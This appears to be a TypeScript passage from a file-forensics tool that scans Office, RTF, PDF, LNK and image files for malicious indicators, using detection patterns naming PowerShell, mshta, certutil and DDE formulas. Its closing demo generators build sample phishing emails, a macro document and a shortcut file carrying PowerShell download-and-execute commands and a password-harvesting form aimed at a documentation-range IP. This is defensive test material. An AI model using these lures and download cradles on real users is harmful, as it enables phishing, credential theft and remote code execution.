    // Check formulas in worksheets AND <ddeLink> inside xl/externalLinks/*.xml!
    for (const extXmlName of names.filter((n) => /^xl\/externalLinks\/.*\.xml$/i.test(n))) {
      const xml = decodeStr(extXmlName);
      const ddeRe = /<ddeLink\b[^>]*>/gi;
      let dm: RegExpExecArray | null;
      while ((dm = ddeRe.exec(xml)) !== null) {
        const svc = dm[0].match(/ddeService=["']([^"']+)["']/i)?.[1] || '';
        const topic = dm[0].match(/ddeTopic=["']([^"']+)["']/i)?.[1] || '';
        formulaThreats.push(`${extXmlName}: ddeLink service="${svc}" topic="${topic}"`);
      }
    }
    for (const ws of names.filter((n) => /^xl\/(?:worksheets|macrosheets)\/.*\.xml$/i.test(n))) {
      const xml = decodeStr(ws);
      const matches = xml.match(/(?:=CMD\||=WEBSERVICE\(|=EXEC\(|=CALL\(|=REGISTER\(|DDEAUTO|powershell|mshta)[^<]{0,120}/gi);
      if (matches) {
        matches.slice(0, 5).forEach((x) => formulaThreats.push(`${ws}: ${x}`));
      }
    }
    if (formulaThreats.length > 0) {
      findings.push({
        id: 'excel_dde_formula',
        severity: 'critical',
        category: 'Excel 公式 / DDE 注入',
        mitre: 'T1559.002',
        title: `检测到 Excel 危险命令公式 / XLM4 / DDE 调用 (${formulaThreats.length} 处)`,
        detail: formulaThreats.slice(0, 3).join('；'),
      });
    }
  }

  // 4. Embedded binaries / OLE objects inside Office
  const embeddedFiles: EmbeddedChildArtifact[] = [];
  for (const emb of names.filter((n) => /\/embeddings\//i.test(n))) {
    const b = zipEntries[emb];
    if (!b || b.length === 0) continue;
    const base = emb.split('/').pop() || emb;
    embeddedFiles.push({
      id: `emb_${embeddedFiles.length}_${base}`,
      name: base,
      size: b.length,
      sha256: sha256Fn(b),
      suspicious: 'Office 内嵌 OLE / 二进制对象（支持点击递归分析）',
      bytes: b,
    });
  }
  if (embeddedFiles.length > 0) {
    findings.push({
      id: 'office_embeddings',
      severity: 'high',
      category: '内嵌对象',
      mitre: 'T1027.009',
      title: `Office 文档内嵌 ${embeddedFiles.length} 个独立对象 (embeddings/)`,
      detail: embeddedFiles.map((e) => `${e.name} (${e.size} B)`).join(', '),
    });
  }

  // 5. Readable Document Text Preview
  let textPreview = '';
  if (isWord) {
    textPreview = stripXmlTags(decodeStr('word/document.xml')).slice(0, 5000);
  } else if (isExcel) {
    textPreview = stripXmlTags(decodeStr('xl/sharedStrings.xml')).slice(0, 5000);
  } else if (isPpt) {
    const slides = names
      .filter((n) => /^ppt\/slides\/slide\d+\.xml$/i.test(n))
      .sort()
      .slice(0, 20);
    textPreview = slides
      .map((s, idx) => `[Slide ${idx + 1}] ${stripXmlTags(decodeStr(s))}`)
      .join('\n')
      .slice(0, 5000);
  }

  return {
    suite,
    isLegacyOle2: false,
    metadata,
    hasMacros,
    macroIndicators,
    macroCodeSnippets,
    externalRelations,
    hiddenSheets,
    formulaThreats,
    oleStreams,
    textPreview,
    embeddedFiles,
  };
}

export function parseLegacyOle2Office(
  entries: Ole2Entry[],
  rawBytes: Uint8Array,
  findings: DeepFinding[],
): OfficeAnalysis {
  const names = entries.map((e) => e.name);
  let suite: OfficeAnalysis['suite'] = 'OLE2 Compound Document';
  if (names.includes('WordDocument')) suite = 'Word';
  else if (names.includes('Workbook') || names.includes('Book')) suite = 'Excel';
  else if (names.includes('PowerPoint Document')) suite = 'PowerPoint';

  let hasMacros = names.some((n) => /^(Macros|VBA|_VBA_PROJECT_CUR|dir)$/i.test(n));
  const hasOle10 = names.some((n) => /Ole10Native|ObjectPool/i.test(n));
  const scan = scanVbaPayloadStrings(rawBytes);

  const oleStreams = entries
    .filter((e) => e.type === 2)
    .map((e) => ({
      name: e.name,
      size: e.size,
      suspicious: /^(Macros|VBA|_VBA_PROJECT_CUR|.*Ole10Native|Equation Native)$/i.test(e.name)
        ? '敏感宏 / 嵌入对象流'
        : undefined,
    }));

  // PowerPoint binary (.ppt) stores VBA projects inside zlib-compressed ExOleObjStg (recType 0x1011) records!
  if (suite === 'PowerPoint') {
    const pptEntry = entries.find((e) => e.name === 'PowerPoint Document' && e.bytes);
    if (pptEntry?.bytes) {
      const ps = pptEntry.bytes;
      const pdv = new DataView(ps.buffer, ps.byteOffset, ps.byteLength);
      for (let i = 0; i < ps.length - 16; i++) {
        if (ps[i] === 0x11 && ps[i + 1] === 0x10) {
          const recLen = pdv.getUint32(i + 2, true);
          if (recLen > 16 && i + 6 + recLen <= ps.length && ps[i + 10] === 0x78) {
            try {
              const zSlice = ps.subarray(i + 10, i + 6 + recLen);
              const chunks: Uint8Array[] = [];
              const inf = new Inflate((c) => chunks.push(c));
              inf.push(zSlice.subarray(2), false);
              const total = chunks.reduce((acc, c) => acc + c.length, 0);
              if (total >= 512) {
                const dec = new Uint8Array(total);
                let pos = 0;
                for (const c of chunks) {
                  dec.set(c, pos);
                  pos += c.length;
                }
                const innerEntries = parseOle2Cfbf(dec);
                if (innerEntries.some((ie) => /^(VBA|_VBA_PROJECT|PROJECT|dir)$/i.test(ie.name))) {
                  hasMacros = true;
                  const innerScan = scanVbaPayloadStrings(dec);
                  for (const ind of innerScan.indicators) {
                    if (!scan.indicators.includes(ind)) scan.indicators.push(ind);
                  }
                  for (const sn of innerScan.snippets) {
                    if (scan.snippets.length < 10) scan.snippets.push(sn);
                  }
                  for (const ie of innerEntries.filter((x) => x.type === 2)) {
                    oleStreams.push({
                      name: `ExOleObjStg(zlib) :: ${ie.name}`,
                      size: ie.size,
                      suspicious: /^(VBA|_VBA_PROJECT|PROJECT|Module\d*|dir)$/i.test(ie.name)
                        ? 'PPT 压缩内嵌 VBA 宏流'
                        : undefined,
                    });
                  }
                }
              }
            } catch {
              // ignore non-zlib 0x1011 match
            }
          }
        }
      }
    }
  }

  if (hasMacros) {
    findings.push({
      id: 'ole2_vba',
      severity: 'critical',
      category: 'Legacy Office VBA 宏',
      mitre: 'T1204.002',
      title: `传统 OLE2 ${suite} 文档包含 VBA 宏目录流`,
      detail:
        scan.indicators.length > 0
          ? `检测到宏执行特征：${scan.indicators.join('；')}`
          : '文档包含 Macros / VBA / _VBA_PROJECT_CUR 流。',
    });
  }
  if (hasOle10) {
    findings.push({
      id: 'ole2_ole10',
      severity: 'high',
      category: 'OLE 嵌入对象',
      mitre: 'T1027.009',
      title: '检测到 Ole10Native / ObjectPool 嵌套对象流',
      detail: '攻击者常在传统 Office 文档中通过 Ole10Native 打包隐藏可执行载荷或脚本。',
    });
  }

  return {
    suite,
    isLegacyOle2: true,
    metadata: {
      格式: 'OLE2 Compound File Binary Format (MS-CFB)',
      内部流数量: String(oleStreams.length),
    },
    hasMacros,
    macroIndicators: scan.indicators,
    macroCodeSnippets: scan.snippets,
    externalRelations: [],
    hiddenSheets: [],
    formulaThreats: [],
    oleStreams,
    textPreview: '',
    embeddedFiles: [],
  };
}

export function parseRtfDeep(bytes: Uint8Array, findings: DeepFinding[]): OfficeAnalysis {
  const raw = new TextDecoder('latin1').decode(bytes.subarray(0, Math.min(bytes.length, 3 * 1024 * 1024)));
  const objCount = (raw.match(/\\object\b/gi) || []).length;
  const objDataCount = (raw.match(/\\objdata\b/gi) || []).length;
  const hasAutoLink = /\\(objautlink|objupdate|objlink)\b/i.test(raw);
  const indicators: string[] = [];
  const snippets: string[] = [];

  if (objCount > 0 || objDataCount > 0) {
    indicators.push(`包含 ${objCount} 个 \\object 及 ${objDataCount} 个 \\objdata 嵌入 OLE 块`);
  }
  if (hasAutoLink) indicators.push('包含自动外部链接更新指令 (\\objautlink / \\objupdate)');

  // Check hex-encoded Equation Editor CLSID or Equation.3 string inside objdata
  const compactHex = raw.replace(/\s+/g, '').toLowerCase();
  const hasEqClsid =
    compactHex.includes('02ce020000000000c000000000000046') ||
    /4571756174696f6e2e33/i.test(compactHex) ||
    /Equation\.3|Equation Native/i.test(raw);

  if (hasEqClsid) {
    indicators.push('命中经典公式编辑器漏洞特征 Equation.3 (CVE-2017-11882 / CVE-2018-0802)！');
    findings.push({
      id: 'rtf_cve_11882',
      severity: 'critical',
      category: 'RTF 漏洞利用',
      mitre: 'T1203',
      title: 'RTF 文档命中 Equation.3 公式编辑器漏洞利用特征 (CVE-2017-11882 / CVE-2018-0802)',
      detail: '在 \\objdata 十六进制流中检出 Microsoft Equation Editor CLSID (0002CE02-...) 或 Equation.3 标识。',
    });
  } else if (objDataCount > 0 || hasAutoLink) {
    findings.push({
      id: 'rtf_ole_obj',
      severity: 'high',
      category: 'RTF 嵌套对象',
      mitre: 'T1203',
      title: `RTF 文档内嵌 ${objDataCount} 个 OLE 对象数据块 (\\objdata)`,
      detail: indicators.join('；'),
    });
  }

  // Check for embedded PE MZ or OLE2 hex header in objdata
  if (compactHex.includes('d0cf11e0a1b11ae1')) {
    snippets.push('检出十六进制编码的 OLE2 复合对象头 (d0cf11e0a1b11ae1)');
  }
  if (compactHex.includes('4d5a9000')) {
    snippets.push('检出十六进制编码的 Windows PE 可执行头 (4d5a9000)');
  }

  return {
    suite: 'RTF Document',
    isLegacyOle2: false,
    metadata: {
      格式: 'Rich Text Format (RTF)',
      '\\object 数量': String(objCount),
      '\\objdata 数量': String(objDataCount),
    },
    hasMacros: false,
    macroIndicators: indicators,
    macroCodeSnippets: snippets,
    externalRelations: [],
    hiddenSheets: [],
    formulaThreats: [],
    oleStreams: [],
    textPreview: raw.replace(/\\[a-z]+-?\d* ?|[{}]/gi, ' ').replace(/\s+/g, ' ').trim().slice(0, 2000),
    embeddedFiles: [],
  };
}

/* ============================================================================
   4. Deep PDF Forensic Parser (Metadata + Tags + /URI + /JS + FlateDecode scan)
   ============================================================================ */

export function parsePdfDeep(bytes: Uint8Array, findings: DeepFinding[]): PdfAnalysis {
  const raw = new TextDecoder('latin1').decode(bytes.subarray(0, Math.min(bytes.length, 4 * 1024 * 1024)));
  const version = raw.match(/%PDF-(\d+\.\d+)/)?.[1] || '未知';
  const pageCount = (raw.match(/\/Type\s*\/Page\b(?!s)/g) || []).length;
  const objectCount = (raw.match(/\b\d+\s+\d+\s+obj\b/g) || []).length;
  const encrypted = /\/Encrypt\b/.test(raw);

  const metadata: Record<string, string> = {};
  for (const field of ['Title', 'Author', 'Creator', 'Producer', 'CreationDate', 'ModDate']) {
    const m = raw.match(new RegExp(`\\/${field}\\s*\\(([^)]{1,200})\\)`));
    if (m?.[1]) metadata[field] = m[1].replace(/\\([()\\])/g, '$1').trim();
  }

  const trackedTags = [
    '/JavaScript',
    '/JS',
    '/OpenAction',
    '/AA',
    '/Launch',
    '/EmbeddedFile',
    '/RichMedia',
    '/XFA',
    '/AcroForm',
    '/ObjStm',
    '/SubmitForm',
    '/GoToR',
    '/URI',
  ];
  const tagCounts: Record<string, number> = {};
  for (const t of trackedTags) {
    const cnt = (raw.match(new RegExp(t.replace('/', '\\/') + '\\b', 'g')) || []).length;
    if (cnt > 0) tagCounts[t] = cnt;
  }

  const uris = Array.from(
    new Set(
      Array.from(raw.matchAll(/\/URI\s*\(([^)]{4,300})\)/g)).map((m) => m[1].replace(/\\([()\\])/g, '$1')),
    ),
  ).slice(0, 50);

  const jsSnippets = Array.from(raw.matchAll(/\/JS\s*\(([^)]{3,400})\)/g))
    .map((m) => m[1].replace(/\\([()\\])/g, '$1'))
    .slice(0, 12);

  // Attempt FlateDecode stream decompression to expose hidden JS / URLs
  const decompressedStreamHits: string[] = [];
  const streamRe = /stream\r?\n/g;
  let sm: RegExpExecArray | null;
  let scanned = 0;
  while ((sm = streamRe.exec(raw)) !== null && scanned < 25) {
    scanned++;
    const startIdx = sm.index + sm[0].length;
    const endIdx = raw.indexOf('endstream', startIdx);
    if (endIdx < 0 || endIdx - startIdx > 256 * 1024) continue;
    const slice = bytes.subarray(startIdx, endIdx);
    if (slice.length > 4 && slice[0] === 0x78) {
      try {
        const dec = new TextDecoder('utf-8', { fatal: false }).decode(unzlibSync(slice));
        if (/(eval\s*\(|app\.alert|this\.exportDataObject|https?:\/\/|powershell|cmd\.exe|unescape\()/i.test(dec)) {
          decompressedStreamHits.push(dec.replace(/[\r\n]+/g, ' ').slice(0, 260));
        }
      } catch {
        // non-zlib stream
      }
    }
  }

  const riskyKeys = Object.keys(tagCounts).filter((k) =>
    ['/JavaScript', '/JS', '/OpenAction', '/AA', '/Launch', '/EmbeddedFile', '/XFA', '/GoToR'].includes(k),
  );
  if (riskyKeys.length > 0) {
    findings.push({
      id: 'pdf_active',
      severity: riskyKeys.some((k) => ['/JavaScript', '/JS', '/Launch', '/EmbeddedFile'].includes(k))
        ? 'critical'
        : 'high',
      category: 'PDF 主动威胁标签',
      mitre: 'T1204.002',
      title: `PDF 文档包含高危自动执行 / 脚本 / 嵌入对象标签 (${riskyKeys.join(', ')})`,
      detail:
        jsSnippets.length > 0
          ? `提取到内联 JS 片段：${jsSnippets[0].slice(0, 160)}`
          : `命中风险标签计数：${riskyKeys.map((k) => `${k}×${tagCounts[k]}`).join(', ')}`,
    });
  }
  if (decompressedStreamHits.length > 0) {
    findings.push({
      id: 'pdf_flate_hits',
      severity: 'high',
      category: 'PDF 压缩流审计',
      mitre: 'T1027',
      title: `解压 FlateDecode 对象流发现 ${decompressedStreamHits.length} 处隐藏脚本/外链`,
      detail: decompressedStreamHits[0],
    });
  }

  return {
    version,
    pageCount,
    objectCount,
    encrypted,
    metadata,
    tagCounts,
    uris,
    jsSnippets,
    decompressedStreamHits,
  };
}

/* ============================================================================
   5. Windows .lnk (MS-SHLLINK) Deep Binary Parser (incl. Attacker MachineID!)
   ============================================================================ */

export function parseWindowsLnk(bytes: Uint8Array, findings: DeepFinding[]): LnkAnalysis | undefined {
  if (bytes.length < 76) return undefined;
  const dv = new DataView(bytes.buffer, bytes.byteOffset, bytes.byteLength);
  if (dv.getUint32(0, true) !== 0x0000004c) return undefined;

  const linkFlags = dv.getUint32(20, true);
  const creationTime = filetimeToIso(dv.getUint32(28, true), dv.getUint32(32, true));
  const accessTime = filetimeToIso(dv.getUint32(36, true), dv.getUint32(40, true));
  const writeTime = filetimeToIso(dv.getUint32(44, true), dv.getUint32(48, true));
  const fileSize = dv.getUint32(52, true);
  const showCmdVal = dv.getUint32(60, true);

  const showMap: Record<number, string> = {
    1: 'SW_SHOWNORMAL (正常窗口)',
    3: 'SW_SHOWMAXIMIZED (最大化)',
    7: 'SW_SHOWMINNOACTIVE (后台最小化隐蔽运行!)',
    0: 'SW_HIDE (完全隐藏窗口!)',
  };
  const showCommand = showMap[showCmdVal] || `ShowCommand #${showCmdVal}`;

  const hasIdList = Boolean(linkFlags & 0x01);
  const hasLinkInfo = Boolean(linkFlags & 0x02);
  const hasName = Boolean(linkFlags & 0x04);
  const hasRelPath = Boolean(linkFlags & 0x08);
  const hasWorkDir = Boolean(linkFlags & 0x10);
  const hasArgs = Boolean(linkFlags & 0x20);
  const hasIcon = Boolean(linkFlags & 0x40);
  const isUnicode = Boolean(linkFlags & 0x80);

  const flags: string[] = [];
  if (hasIdList) flags.push('HasLinkTargetIDList');
  if (hasLinkInfo) flags.push('HasLinkInfo');
  if (hasArgs) flags.push('HasArguments');
  if (hasIcon) flags.push('HasIconLocation');
  if (isUnicode) flags.push('IsUnicode');

  let pos = 76;
  // 1. Skip LinkTargetIDList
  if (hasIdList && pos + 2 <= bytes.length) {
    const idListSize = dv.getUint16(pos, true);
    pos += 2 + idListSize;
  }

  // 2. Parse LinkInfo (LocalBasePath)
  let targetPath = '';
  if (hasLinkInfo && pos + 4 <= bytes.length) {
    const liSize = dv.getUint32(pos, true);
    if (liSize >= 28 && pos + liSize <= bytes.length) {
      const liFlags = dv.getUint32(pos + 8, true);
      if (liFlags & 0x01) {
        const localBaseOff = dv.getUint32(pos + 16, true);
        if (localBaseOff > 0 && pos + localBaseOff < pos + liSize) {
          let s = '';
          for (let i = pos + localBaseOff; i < pos + liSize && bytes[i] !== 0; i++) {
            s += String.fromCharCode(bytes[i]);
          }
          targetPath = s;
        }
      }
      pos += liSize;
    }
  }

  // 3. Parse StringData (Name, RelativePath, WorkingDir, CommandLineArguments, IconLocation)
  const readCountedStr = (): string => {
    if (pos + 2 > bytes.length) return '';
    const count = dv.getUint16(pos, true);
    pos += 2;
    const byteLen = isUnicode ? count * 2 : count;
    if (pos + byteLen > bytes.length) return '';
    const slice = bytes.subarray(pos, pos + byteLen);
    pos += byteLen;
    return isUnicode
      ? new TextDecoder('utf-16le', { fatal: false }).decode(slice)
      : new TextDecoder('latin1').decode(slice);
  };

  if (hasName) readCountedStr();
  const relativePath = hasRelPath ? readCountedStr() : '';
  const workingDir = hasWorkDir ? readCountedStr() : '';
  const args = hasArgs ? readCountedStr() : '';
  const iconLocation = hasIcon ? readCountedStr() : '';

  // 4. Parse ExtraData Blocks (TrackerDataBlock 0xA0000003 -> Attacker MachineID!)
  let machineId: string | undefined;
  let guard = 0;
  while (pos + 4 <= bytes.length && guard < 32) {
    guard++;
    const blkSize = dv.getUint32(pos, true);
    if (blkSize < 8 || pos + blkSize > bytes.length) break;
    const blkSig = dv.getUint32(pos + 4, true);
    if (blkSig === 0xa0000003 && blkSize >= 32) {
      // TrackerDataBlock: MachineID is 16-byte ASCII at block offset 16
      let mid = '';
      for (let i = pos + 16; i < pos + 32 && bytes[i] !== 0; i++) {
        if (bytes[i] >= 32 && bytes[i] <= 126) mid += String.fromCharCode(bytes[i]);
      }
      if (mid) machineId = mid;
    }
    pos += blkSize;
  }

  const combinedCmd = `${targetPath} ${relativePath} ${args}`;
  if (/(powershell|cmd\.exe|mshta|wscript|cscript|rundll32|regsvr32|certutil|curl|bitsadmin)/i.test(combinedCmd)) {
    findings.push({
      id: 'lnk_lolbin',
      severity: 'critical',
      category: '恶意 LNK 快捷方式',
      mitre: 'T1204.002',
      title: 'Windows 快捷方式 (.lnk) 指向系统高危执行程序 (LOLBin) 并携带命令行参数',
      detail: `目标=${targetPath || relativePath} | 参数=${args.slice(0, 220)}`,
    });
  }
  if (showCmdVal === 7 || showCmdVal === 0) {
    findings.push({
      id: 'lnk_stealth',
      severity: 'high',
      category: 'LNK 隐蔽执行',
      mitre: 'T1564.003',
      title: `LNK 配置了隐蔽窗口运行模式 (${showCommand})`,
      detail: '恶意钓鱼快捷方式常通过最小化/隐藏窗口运行 PowerShell 或脚本以躲避用户察觉。',
    });
  }
  if (machineId) {
    findings.push({
      id: 'lnk_machine_id',
      severity: 'low',
      category: 'LNK 制作源主机溯源',
      title: `从 TrackerDataBlock 提取到快捷方式制作主机名：${machineId}`,
      detail: `攻击者创建该 .lnk 时的计算机 NetBIOS 名称为 ${machineId}，可用于关联同源攻击样本。`,
    });
  }

  return {
    targetPath: targetPath || relativePath || '—',
    relativePath,
    workingDir,
    arguments: args,
    iconLocation,
    showCommand,
    fileSize,
    creationTime,
    writeTime,
    accessTime,
    machineId,
    flags,
  };
}

/* ============================================================================
   6. Image Polyglot / Stego Trailing Payload Detector (PNG / JPEG)
   ============================================================================ */

export function detectImagePolyglot(bytes: Uint8Array, findings: DeepFinding[]): ImagePolyglotInfo | undefined {
  // PNG: 89 50 4E 47 0D 0A 1A 0A -> scan for IEND (49 45 4E 44) + 4 byte CRC
  if (bytes.length > 24 && bytes[0] === 0x89 && bytes[1] === 0x50 && bytes[2] === 0x4e && bytes[3] === 0x47) {
    for (let i = 8; i + 8 <= bytes.length; i++) {
      if (bytes[i] === 0x49 && bytes[i + 1] === 0x45 && bytes[i + 2] === 0x4e && bytes[i + 3] === 0x44) {
        const endOff = i + 8;
        const trailing = bytes.length - endOff;
        if (trailing >= 16) {
          const tb = bytes.subarray(endOff);
          const magic = Array.from(tb.subarray(0, 4), (b) => b.toString(16).padStart(2, '0')).join(' ').toUpperCase();
          let hint = '未知尾部附加数据';
          if (tb[0] === 0x50 && tb[1] === 0x4b) hint = 'PNG 图种：IEND 之后隐藏了 ZIP 压缩包！';
          else if (tb[0] === 0x4d && tb[1] === 0x5a) hint = 'PNG 图种：IEND 之后隐藏了 Windows PE 可执行程序！';
          else if (tb[0] === 0x7f && tb[1] === 0x45) hint = 'PNG 图种：IEND 之后隐藏了 Linux ELF 程序！';
          findings.push({
            id: 'img_polyglot',
            severity: 'high',
            category: '图片尾部隐藏载荷 (图种)',
            mitre: 'T1027.003',
            title: `PNG 文件 IEND 结束标记后存在 ${trailing} 字节隐藏数据`,
            detail: `偏移 0x${endOff.toString(16)}，头部魔数 ${magic} — ${hint}`,
          });
          return { imageType: 'PNG', declaredEndOffset: endOff, trailingSize: trailing, trailingMagic: magic, hint, trailingBytes: tb };
        }
        return { imageType: 'PNG', declaredEndOffset: endOff, trailingSize: 0, trailingMagic: '', hint: '标准 PNG，无尾部附加数据' };
      }
    }
  }

  // JPEG: FF D8 FF -> scan from end for FF D9
  if (bytes.length > 16 && bytes[0] === 0xff && bytes[1] === 0xd8 && bytes[2] === 0xff) {
    // Find first EOI after valid body if a ZIP/PE is appended after EOI
    let eoiEnd = -1;
    for (let i = 2; i < bytes.length - 1; i++) {
      if (bytes[i] === 0xff && bytes[i + 1] === 0xd9) {
        const after = i + 2;
        if (bytes.length - after >= 16) {
          const b0 = bytes[after];
          const b1 = bytes[after + 1];
          if ((b0 === 0x50 && b1 === 0x4b) || (b0 === 0x4d && b1 === 0x5a) || (b0 === 0x7f && b1 === 0x45)) {
            eoiEnd = after;
            break;
          }
        }
        eoiEnd = after;
      }
    }
    if (eoiEnd > 0 && bytes.length - eoiEnd >= 32) {
      const tb = bytes.subarray(eoiEnd);
      const trailing = tb.length;
      const magic = Array.from(tb.subarray(0, 4), (b) => b.toString(16).padStart(2, '0')).join(' ').toUpperCase();
      let hint = 'JPEG 结束符 FF D9 后附加了额外数据';
      if (tb[0] === 0x50 && tb[1] === 0x4b) hint = 'JPEG 图种：隐藏了 ZIP 归档载荷！';
      else if (tb[0] === 0x4d && tb[1] === 0x5a) hint = 'JPEG 图种：隐藏了 Windows PE 可执行程序！';
      findings.push({
        id: 'img_polyglot',
        severity: 'high',
        category: '图片尾部隐藏载荷 (图种)',
        mitre: 'T1027.003',
        title: `JPEG 文件结束符后存在 ${trailing} 字节隐藏附加数据`,
        detail: `偏移 0x${eoiEnd.toString(16)}，头部魔数 ${magic} — ${hint}`,
      });
      return { imageType: 'JPEG', declaredEndOffset: eoiEnd, trailingSize: trailing, trailingMagic: magic, hint, trailingBytes: tb };
    }
  }
  return undefined;
}

/* ============================================================================
   7. Built-in Realistic SecOps Demo Generators (.eml, .docm, .lnk)
   ============================================================================ */

export function createDemoPhishingEml(): { name: string; bytes: Uint8Array } {
  const innerScript = `powershell.exe -NoP -W Hidden -c IEX(New-Object Net.WebClient).DownloadString('http://198.51.100.23:8080/invoice_payload.ps1')`;
  const scriptB64 = btoa(innerScript);
  const subjBytes = new TextEncoder().encode('【紧急】2026年度薪酬调整确认明细表');
  let subjBin = '';
  for (let i = 0; i < subjBytes.length; i++) subjBin += String.fromCharCode(subjBytes[i]);
  const subjB64 = btoa(subjBin);
  const eml = `Received: from smtp-out.bulk-promo-ru.net ([198.51.100.23]) by mx01.corp.local with ESMTPS id 9A21F; Mon, 29 Dec 2026 10:15:30 +0800
Authentication-Results: mx01.corp.local; spf=fail (sender IP 198.51.100.23 not authorized for corp.local); dkim=fail; dmarc=fail
Return-Path: <bounce-331@bulk-promo-ru.net>
From: "CFO 财务部通知" <cfo@corp.local>
Reply-To: urgent-finance-verify@external-drop.xyz
To: employee@corp.local
Subject: =?UTF-8?B?${subjB64}?=
Date: Mon, 29 Dec 2026 10:15:25 +0800
Message-ID: <20261229101525.9A21F@bulk-promo-ru.net>
X-Mailer: BulkSender Pro 4.2
MIME-Version: 1.0
Content-Type: multipart/mixed; boundary="BOUNDARY_BLOODOG_EML"

--BOUNDARY_BLOODOG_EML
Content-Type: text/html; charset="UTF-8"
Content-Transfer-Encoding: 8bit

<html><body>
<p>各位同事，请务必在今日 17:00 前核对 2026 年度薪酬调整明细：</p>
<p>在线核对入口：<a href="http://198.51.100.23:8080/sso-login?uid=corp">https://hr.corp.local/salary/2026</a></p>
<form action="http://198.51.100.23:8080/harvest" method="POST"><input name="password" type="password"/></form>
</body></html>

--BOUNDARY_BLOODOG_EML
Content-Type: application/octet-stream; name="2026_Salary_Detail.pdf.ps1"
Content-Disposition: attachment; filename="2026_Salary_Detail.pdf.ps1"
Content-Transfer-Encoding: base64

${scriptB64}

--BOUNDARY_BLOODOG_EML--
`;
  return { name: 'phishing_salary_notice.eml', bytes: new TextEncoder().encode(eml) };
}

export function createDemoMaliciousDocm(zipSyncFn: (files: Record<string, Uint8Array>) => Uint8Array): {
  name: string;
  bytes: Uint8Array;
} {
  const enc = (s: string) => new TextEncoder().encode(s);
  const coreXml = `<?xml version="1.0" encoding="UTF-8"?><cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:title>2026 Q1 薪酬核算表</dc:title><dc:creator>atk_builder</dc:creator><cp:lastModifiedBy>Administrator</cp:lastModifiedBy><dcterms:created>2026-12-28T03:20:00Z</dcterms:created></cp:coreProperties>`;
  const appXml = `<?xml version="1.0" encoding="UTF-8"?><Properties><Application>Microsoft Office Word</Application><Company>ExternalTemp</Company></Properties>`;
  const docXml = `<?xml version="1.0" encoding="UTF-8"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>本文档已加密保护，请点击顶部“启用内容 (Enable Content)”以查看正文。</w:t></w:r></w:p></w:body></w:document>`;
  const settingsRels = `<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://198.51.100.23:8080/templates/evil.dotm" TargetMode="External"/></Relationships>`;
  const fakeVba = enc(
    `Attribute VB_Name = "ThisDocument"\nSub AutoOpen()\n  Dim sh As Object\n  Set sh = CreateObject("WScript.Shell")\n  sh.Run "powershell.exe -NoP -W Hidden -c IEX(New-Object Net.WebClient).DownloadString('http://198.51.100.23:8080/macro.ps1')", 0\nEnd Sub\n`,
  );

  const bytes = zipSyncFn({
    '[Content_Types].xml': enc('<Types/>'),
    'docProps/core.xml': enc(coreXml),
    'docProps/app.xml': enc(appXml),
    'word/document.xml': enc(docXml),
    'word/_rels/settings.xml.rels': enc(settingsRels),
    'word/vbaProject.bin': fakeVba,
  });
  return { name: 'Q1_Compensation_Review.docm', bytes };
}

export function createDemoMaliciousLnk(): { name: string; bytes: Uint8Array } {
  const relPath = '..\\..\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe';
  const workDir = 'C:\\Windows\\System32';
  const psClear = `IEX(New-Object Net.WebClient).DownloadString('http://198.51.100.23:8080/lnk_stage.ps1')`;
  let u16bin = '';
  for (let i = 0; i < psClear.length; i++) {
    u16bin += String.fromCharCode(psClear.charCodeAt(i) & 0xff, (psClear.charCodeAt(i) >> 8) & 0xff);
  }
  const args = `-NoP -NonI -W Hidden -EncodedCommand ${btoa(u16bin)}`;
  const icon = 'C:\\Windows\\System32\\imageres.dll';

  const encodeU16Counted = (s: string): Uint8Array => {
    const out = new Uint8Array(2 + s.length * 2);
    const d = new DataView(out.buffer);
    d.setUint16(0, s.length, true);
    for (let i = 0; i < s.length; i++) d.setUint16(2 + i * 2, s.charCodeAt(i), true);
    return out;
  };

  const parts = [encodeU16Counted(relPath), encodeU16Counted(workDir), encodeU16Counted(args), encodeU16Counted(icon)];
  const strTotal = parts.reduce((a, b) => a + b.length, 0);

  // TrackerDataBlock (96 bytes) containing MachineID = "DESKTOP-ATK01"
  const tracker = new Uint8Array(96);
  const tdv = new DataView(tracker.buffer);
  tdv.setUint32(0, 96, true);
  tdv.setUint32(4, 0xa0000003, true);
  tdv.setUint32(8, 88, true);
  const mid = 'DESKTOP-ATK01';
  for (let i = 0; i < mid.length; i++) tracker[16 + i] = mid.charCodeAt(i);

  const buf = new Uint8Array(76 + strTotal + 96 + 4);
  const dv = new DataView(buf.buffer);
  dv.setUint32(0, 0x0000004c, true); // HeaderSize
  // CLSID 00021401-0000-0000-C000-000000000046
  buf.set([0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0xc0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46], 4);
  // LinkFlags: HasRelativePath(0x08) | HasWorkingDir(0x10) | HasArguments(0x20) | HasIconLocation(0x40) | IsUnicode(0x80)
  dv.setUint32(20, 0x08 | 0x10 | 0x20 | 0x40 | 0x80, true);
  dv.setUint32(60, 7, true); // SW_SHOWMINNOACTIVE!

  let off = 76;
  for (const p of parts) {
    buf.set(p, off);
    off += p.length;
  }
  buf.set(tracker, off);
  return { name: 'Invoice_2026_PDF.lnk', bytes: buf };
}
